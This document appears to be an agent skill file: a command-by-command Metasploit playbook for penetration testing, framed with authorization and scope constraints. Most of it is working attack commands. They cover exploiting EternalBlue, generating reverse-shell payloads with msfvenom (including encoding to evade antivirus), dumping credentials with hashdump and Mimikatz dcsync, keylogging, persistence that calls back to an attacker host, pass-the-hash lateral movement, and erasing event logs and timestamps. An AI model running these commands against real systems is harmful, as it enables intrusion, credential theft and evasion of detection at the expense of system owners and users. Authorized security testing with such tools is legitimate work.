---
name: metasploit-guide
description: Metasploit Framework comprehensive usage including msfconsole, module types (exploit/auxiliary/post/payload), msfvenom payload generation, multi/handler setup, Meterpreter commands, post-exploitation modules, pivoting in Metasploit, database integration. Use when using Metasploit Framework for exploitation or post-exploitation.
---

# Metasploit Guide

## Purpose

Provide a comprehensive reference for using Metasploit Framework during penetration testing engagements. Covers msfconsole operation, module selection and configuration, payload generation with msfvenom, Meterpreter usage, post-exploitation techniques, pivoting through compromised hosts, and database integration for organized engagement tracking.

## Prerequisites

- Metasploit Framework installed (Kali Linux or standalone installation)
- PostgreSQL database configured for Metasploit workspace management
- Network connectivity to target systems (authorized scope)
- Understanding of target operating systems and services
- Written authorization for exploitation testing
- Familiarity with TCP/IP networking and common service protocols

## Core Workflow

### Phase 1 - Database Setup and Workspace Management

1. Initialize and start the PostgreSQL database
2. Create engagement-specific workspaces
3. Import scan results from Nmap or other scanners
4. Organize targets and track progress

```bash
# Initialize Metasploit database
sudo msfdb init
sudo msfdb start

# Start msfconsole
msfconsole -q

# Database status check
msf6> db_status

# Workspace management
msf6> workspace                    # List workspaces
msf6> workspace -a engagement_name # Create new workspace
msf6> workspace engagement_name    # Switch to workspace
msf6> workspace -d old_workspace   # Delete workspace

# Import Nmap scan results
msf6> db_import /path/to/nmap_scan.xml

# Or run Nmap directly from Metasploit
msf6> db_nmap -sS -sV -p- -T4 -oA msf_scan TARGET_RANGE

# View imported data
msf6> hosts                  # List discovered hosts
msf6> hosts -c address,os_name,os_flavor  # Specific columns
msf6> services               # List discovered services
msf6> services -p 445        # Filter by port
msf6> services -s http       # Filter by service name
msf6> vulns                  # List discovered vulnerabilities

# Tag and organize hosts
msf6> hosts -t priority_high TARGET_IP
```

### Phase 2 - Module Selection and Configuration

1. Search for relevant exploit and auxiliary modules
2. Configure module options for the target
3. Select appropriate payloads
4. Validate configuration before execution

```bash
# Search for modules
msf6> search type:exploit platform:windows smb
msf6> search cve:2021-34527    # PrintNightmare
msf6> search name:eternal      # EternalBlue family
msf6> search type:auxiliary http dir

# Module types:
# exploit    - Active exploitation modules
# auxiliary  - Scanning, fuzzing, brute force (no payload)
# post       - Post-exploitation modules
# payload    - Code to run on exploited target
# encoder    - Payload encoding for evasion
# nop        - NOP sled generators
# evasion    - AV evasion framework

# Use a module
msf6> use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(ms17_010_eternalblue)> info        # Full module details
msf6 exploit(ms17_010_eternalblue)> options      # Show required options
msf6 exploit(ms17_010_eternalblue)> advanced     # Show advanced options

# Configure module
msf6 exploit(ms17_010_eternalblue)> set RHOSTS TARGET_IP
msf6 exploit(ms17_010_eternalblue)> set RPORT 445
msf6 exploit(ms17_010_eternalblue)> set LHOST ATTACKER_IP
msf6 exploit(ms17_010_eternalblue)> set LPORT 4444

# Payload selection
msf6 exploit(ms17_010_eternalblue)> show payloads
msf6 exploit(ms17_010_eternalblue)> set PAYLOAD windows/x64/meterpreter/reverse_tcp

# Common payloads:
# windows/x64/meterpreter/reverse_tcp    - Windows 64-bit staged Meterpreter
# windows/meterpreter/reverse_tcp        - Windows 32-bit staged Meterpreter
# windows/x64/meterpreter_reverse_tcp    - Windows 64-bit stageless
# linux/x64/meterpreter/reverse_tcp      - Linux 64-bit Meterpreter
# java/meterpreter/reverse_tcp           - Java Meterpreter (cross-platform)
# php/meterpreter/reverse_tcp            - PHP Meterpreter (web shells)
# cmd/unix/reverse_bash                  - Simple bash reverse shell
# generic/shell_reverse_tcp              - Basic reverse shell

# Validate and execute
msf6 exploit(ms17_010_eternalblue)> check    # Check if target is vulnerable (if supported)
msf6 exploit(ms17_010_eternalblue)> exploit   # Execute (alias: run)
msf6 exploit(ms17_010_eternalblue)> exploit -j # Run as background job
```

### Phase 3 - Msfvenom Payload Generation

1. Select payload type based on target platform and delivery method
2. Configure payload options and encoding
3. Generate payload in appropriate format
4. Set up handler for incoming connections

```bash
# Windows payloads
# Staged Meterpreter EXE
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 -f exe -o shell.exe

# Stageless Meterpreter EXE
msfvenom -p windows/x64/meterpreter_reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 -f exe -o shell_stageless.exe

# Windows DLL
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 -f dll -o payload.dll

# PowerShell payload
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 -f psh -o payload.ps1

# HTA payload
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 -f hta-psh -o payload.hta

# Linux payloads
msfvenom -p linux/x64/meterpreter/reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 -f elf -o shell.elf

# Python payload
msfvenom -p python/meterpreter/reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 -o payload.py

# Web payloads
# PHP
msfvenom -p php/meterpreter/reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 -f raw -o shell.php

# JSP
msfvenom -p java/jsp_shell_reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 -f raw -o shell.jsp

# ASP
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 -f asp -o shell.asp

# Encoding for evasion
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 \
  -e x64/xor_dynamic -i 5 -f exe -o encoded_shell.exe

# List encoders and formats
msfvenom --list encoders
msfvenom --list formats
msfvenom --list payloads
```

### Phase 4 - Handler Setup and Session Management

1. Configure multi/handler for incoming connections
2. Manage multiple sessions across targets
3. Interact with and background sessions
4. Upgrade shell sessions to Meterpreter

```bash
# Multi/handler setup
msf6> use exploit/multi/handler
msf6 exploit(handler)> set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(handler)> set LHOST 0.0.0.0
msf6 exploit(handler)> set LPORT 4444
msf6 exploit(handler)> set ExitOnSession false
msf6 exploit(handler)> exploit -j

# Multiple handlers on different ports
msf6> use exploit/multi/handler
msf6 exploit(handler)> set PAYLOAD linux/x64/meterpreter/reverse_tcp
msf6 exploit(handler)> set LPORT 5555
msf6 exploit(handler)> exploit -j

# Session management
msf6> sessions           # List active sessions
msf6> sessions -i 1     # Interact with session 1
msf6> sessions -k 2     # Kill session 2
msf6> sessions -K       # Kill all sessions
msf6> sessions -u 1     # Upgrade shell to Meterpreter

# Background current session
meterpreter> background  # or Ctrl+Z

# Job management
msf6> jobs               # List background jobs
msf6> jobs -k 0          # Kill job 0
msf6> jobs -K            # Kill all jobs

# AutoRunScript - automatically execute commands on new sessions
msf6 exploit(handler)> set AutoRunScript multi_console_command \
  -cl "sysinfo; getuid; hashdump"
```

### Phase 5 - Meterpreter Post-Exploitation

1. Gather system information and situational awareness
2. Harvest credentials and tokens
3. Pivot through compromised hosts
4. Maintain persistent access

```bash
# System information
meterpreter> sysinfo           # System details
meterpreter> getuid            # Current user
meterpreter> getpid            # Current process ID
meterpreter> ps                # Process list
meterpreter> ipconfig          # Network interfaces (Windows)
meterpreter> ifconfig          # Network interfaces (Linux)
meterpreter> route             # Routing table
meterpreter> arp               # ARP cache

# File system operations
meterpreter> pwd               # Current directory
meterpreter> ls                # List directory
meterpreter> cd C:\\Users       # Change directory
meterpreter> download file.txt /local/path/
meterpreter> upload payload.exe C:\\Temp\\
meterpreter> search -f *.pdf -d C:\\Users
meterpreter> cat C:\\Windows\\System32\\drivers\\etc\\hosts

# Privilege escalation
meterpreter> getsystem                    # Attempt SYSTEM privileges
meterpreter> run post/multi/recon/local_exploit_suggester

# Credential harvesting
meterpreter> hashdump                     # Dump SAM hashes
meterpreter> load kiwi                    # Load Mimikatz extension
meterpreter> creds_all                    # All credentials
meterpreter> creds_msv                    # NTLM hashes
meterpreter> creds_kerberos               # Kerberos tickets
meterpreter> creds_wdigest                # WDigest passwords
meterpreter> kiwi_cmd lsadump::dcsync /user:krbtgt
meterpreter> kiwi_cmd sekurlsa::logonpasswords

# Token manipulation
meterpreter> use incognito
meterpreter> list_tokens -u              # List available tokens
meterpreter> impersonate_token "DOMAIN\\Admin"

# Screenshot and keylogging
meterpreter> screenshot                   # Capture screenshot
meterpreter> screenshare                  # Live screen view
meterpreter> keyscan_start                # Start keylogger
meterpreter> keyscan_dump                 # Dump keystrokes
meterpreter> keyscan_stop                 # Stop keylogger

# Process migration
meterpreter> migrate PID                  # Migrate to process
meterpreter> migrate -N explorer.exe      # Migrate by name

# Persistence
meterpreter> run persistence -U -i 30 -p 4444 -r ATTACKER_IP
meterpreter> run post/windows/manage/persistence_exe
```

### Phase 6 - Pivoting and Routing

1. Establish routes through compromised hosts
2. Set up port forwarding for tool access
3. Create SOCKS proxies for full network access
4. Chain pivots through multiple compromised hosts

```bash
# Autoroute - add routes through Meterpreter session
meterpreter> run autoroute -s 10.10.10.0/24    # Add route
meterpreter> run autoroute -p                    # Print routes
meterpreter> background

# Or from msfconsole
msf6> route add 10.10.10.0/24 SESSION_ID
msf6> route print

# SOCKS proxy for proxychains
msf6> use auxiliary/server/socks_proxy
msf6 auxiliary(socks_proxy)> set SRVPORT 1080
msf6 auxiliary(socks_proxy)> set VERSION 5
msf6 auxiliary(socks_proxy)> exploit -j

# Configure proxychains (/etc/proxychains4.conf)
# socks5 127.0.0.1 1080

# Now use any tool through the pivot
# proxychains nmap -sT -p 80,443 10.10.10.0/24
# proxychains curl http://10.10.10.50

# Port forwarding
meterpreter> portfwd add -l 8080 -p 80 -r 10.10.10.50   # Local forward
meterpreter> portfwd add -R -l 9090 -p 9090 -L 0.0.0.0  # Reverse forward
meterpreter> portfwd list                                   # List forwards
meterpreter> portfwd delete -l 8080 -p 80 -r 10.10.10.50 # Delete forward

# Scan through pivot
msf6> use auxiliary/scanner/portscan/tcp
msf6 auxiliary(tcp)> set RHOSTS 10.10.10.0/24
msf6 auxiliary(tcp)> set PORTS 22,80,443,445,3389
msf6 auxiliary(tcp)> set THREADS 10
msf6 auxiliary(tcp)> run

# Double pivot (chain through two sessions)
# Session 1: compromised host A (has route to network B)
# Session 2: compromised host B (has route to network C)
msf6> route add 10.10.10.0/24 1   # Through session 1
msf6> route add 10.20.20.0/24 2   # Through session 2
```

### Phase 7 - Post-Exploitation Modules

1. Run targeted post modules for information gathering
2. Collect evidence of access and impact
3. Perform lateral movement through the network
4. Clean up and document all activities

```bash
# Information gathering post modules
msf6> run post/windows/gather/enum_logged_on_users
msf6> run post/windows/gather/enum_domain
msf6> run post/windows/gather/enum_shares
msf6> run post/windows/gather/enum_applications
msf6> run post/windows/gather/enum_patches
msf6> run post/windows/gather/checkvm
msf6> run post/windows/gather/credentials/credential_collector
msf6> run post/multi/gather/firefox_creds
msf6> run post/multi/gather/ssh_creds
msf6> run post/windows/gather/smart_hashdump

# Linux post modules
msf6> run post/linux/gather/enum_configs
msf6> run post/linux/gather/enum_network
msf6> run post/linux/gather/enum_system
msf6> run post/linux/gather/hashdump
msf6> run post/linux/gather/checkvm

# Lateral movement
msf6> use exploit/windows/smb/psexec
msf6 exploit(psexec)> set RHOSTS NEXT_TARGET
msf6 exploit(psexec)> set SMBUser Administrator
msf6 exploit(psexec)> set SMBPass aad3b435b51404eeaad3b435b51404ee:NTLM_HASH
msf6 exploit(psexec)> exploit

# WMI execution
msf6> use exploit/windows/local/wmi_exec
# Pass-the-hash
msf6> use exploit/windows/smb/psexec_psh

# Cleanup
meterpreter> clearev                  # Clear event logs (document this action)
meterpreter> timestomp file.exe -m "01/01/2020 00:00:00"  # Modify timestamps

# Resource scripts for automation
# Save commands to a .rc file
msf6> makerc /path/to/engagement.rc
# Replay commands
msf6> resource /path/to/engagement.rc
# Or start msfconsole with resource file
msfconsole -r engagement.rc
```

## Quick Reference

| Item | Detail |
|------|--------|
| Start Console | `msfconsole -q` (quiet mode, no banner) |
| Database Init | `sudo msfdb init && sudo msfdb start` |
| Search Modules | `search type:exploit platform:windows name:smb` |
| Show Options | `options` or `show options` in module context |
| Payload List | `msfvenom --list payloads` |
| Handler Setup | `use exploit/multi/handler` + set PAYLOAD + LHOST + LPORT |
| Session List | `sessions` or `sessions -l` |
| Interact Session | `sessions -i SESSION_ID` |
| Autoroute | `run autoroute -s SUBNET/MASK` in Meterpreter |
| SOCKS Proxy | `use auxiliary/server/socks_proxy` with proxychains |
| Port Forward | `portfwd add -l LOCAL -p REMOTE -r TARGET` |
| Resource Script | `makerc file.rc` to save, `resource file.rc` to replay |

## Constraints

- Only use Metasploit against systems explicitly authorized in the scope document
- Never run denial-of-service modules against production systems without explicit approval
- Always use engagement-specific workspaces to avoid data cross-contamination
- Clear event logs only when authorized and document the action in your report
- Retrieve and remove all persistence mechanisms before engagement conclusion
- Use staged payloads for initial access; stageless for stable connections through restrictive networks
- Test exploits in lab environments before using against production targets when possible
- Coordinate exploitation attempts during agreed testing windows
- Document every session, every module executed, and every action taken
- Ensure all generated payloads are deleted from target systems during cleanup
